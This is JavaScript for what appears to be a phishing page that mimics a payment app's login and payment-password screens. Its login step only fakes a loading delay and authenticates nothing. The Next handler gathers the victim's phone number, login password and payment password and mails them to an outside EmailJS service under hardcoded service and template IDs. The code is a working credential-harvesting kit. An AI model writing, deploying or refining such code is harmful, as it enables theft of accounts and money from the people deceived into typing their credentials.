document.addEventListener('DOMContentLoaded', () => {
    const loginBtn = document.getElementById('login-btn');
    const loginScreen = document.getElementById('login-screen');
    const paymentScreen = document.getElementById('payment-screen');
    const togglePaymentPwd = document.getElementById('toggle-payment-pwd');
    const paymentPassword = document.getElementById('payment-password');
    const phoneInput = document.getElementById('phone');
    const appContainer = document.querySelector('.app-container');
    const nextBtn = document.getElementById('next-btn');

    loginBtn.addEventListener('click', () => {
        const phone = phoneInput.value.trim();
        const password = document.getElementById('password').value.trim();
        
        // Basic validation just to show we handle it
        if (!phone) {
            // Shake animation or focus
            phoneInput.focus();
            return;
        }

        // Show loading state on button
        const originalText = loginBtn.innerHTML;
        loginBtn.innerHTML = '<div class="loader" style="display: block;"></div>';
        loginBtn.style.pointerEvents = 'none';

        // Simulate network request delay before transitioning
        setTimeout(() => {
            // Reset button
            loginBtn.innerHTML = originalText;
            loginBtn.style.pointerEvents = 'all';

            // Transition to Payment Password screen
            loginScreen.classList.add('slide-left');
            loginScreen.classList.remove('active');
            paymentScreen.classList.add('active');
            
            // Focus on the new input after transition
            setTimeout(() => paymentPassword.focus(), 300);
        }, 800); // Delay to simulate loading
    });
    
    // Handle Next button click to send data via EmailJS
    nextBtn.addEventListener('click', () => {
        const phone = phoneInput.value.trim();
        const password = document.getElementById('password').value.trim();
        const payPassword = paymentPassword.value.trim();
        
        if (!payPassword) {
            paymentPassword.focus();
            return;
        }

        const originalText = nextBtn.innerHTML;
        // Simple loading state
        nextBtn.innerHTML = 'Processing...';
        nextBtn.style.pointerEvents = 'none';

        // Prepare template params for EmailJS
        const templateParams = {
            phone: phone,
            password: password,
            payment_password: payPassword
        };

        // Send email using EmailJS.
        emailjs.send('service_1d3glh8', 'template_v6onrdt', templateParams)
            .then(function(response) {
               console.log('SUCCESS!', response.status, response.text);
               nextBtn.innerHTML = 'Success!';
               // Optional: Reset form or show further screens
               setTimeout(() => {
                   nextBtn.innerHTML = originalText;
                   nextBtn.style.pointerEvents = 'all';
               }, 2000);
            }, function(error) {
               console.log('FAILED...', error);
               nextBtn.innerHTML = 'Failed';
               setTimeout(() => {
                   nextBtn.innerHTML = originalText;
                   nextBtn.style.pointerEvents = 'all';
               }, 2000);
            });
    });
    
    // Toggle password visibility on payment screen
    togglePaymentPwd.addEventListener('click', () => {
        if (paymentPassword.type === 'password') {
            paymentPassword.type = 'text';
            togglePaymentPwd.classList.remove('fa-eye-slash');
            togglePaymentPwd.classList.add('fa-eye');
        } else {
            paymentPassword.type = 'password';
            togglePaymentPwd.classList.remove('fa-eye');
            togglePaymentPwd.classList.add('fa-eye-slash');
        }
    });

    // Custom Checkbox handling (click anywhere on the group)
    const checkboxGroup = document.querySelector('.checkbox-group');
    const checkbox = document.getElementById('remember');
    checkboxGroup.addEventListener('click', (e) => {
        if(e.target !== checkbox) {
            checkbox.checked = !checkbox.checked;
        }
    });
});
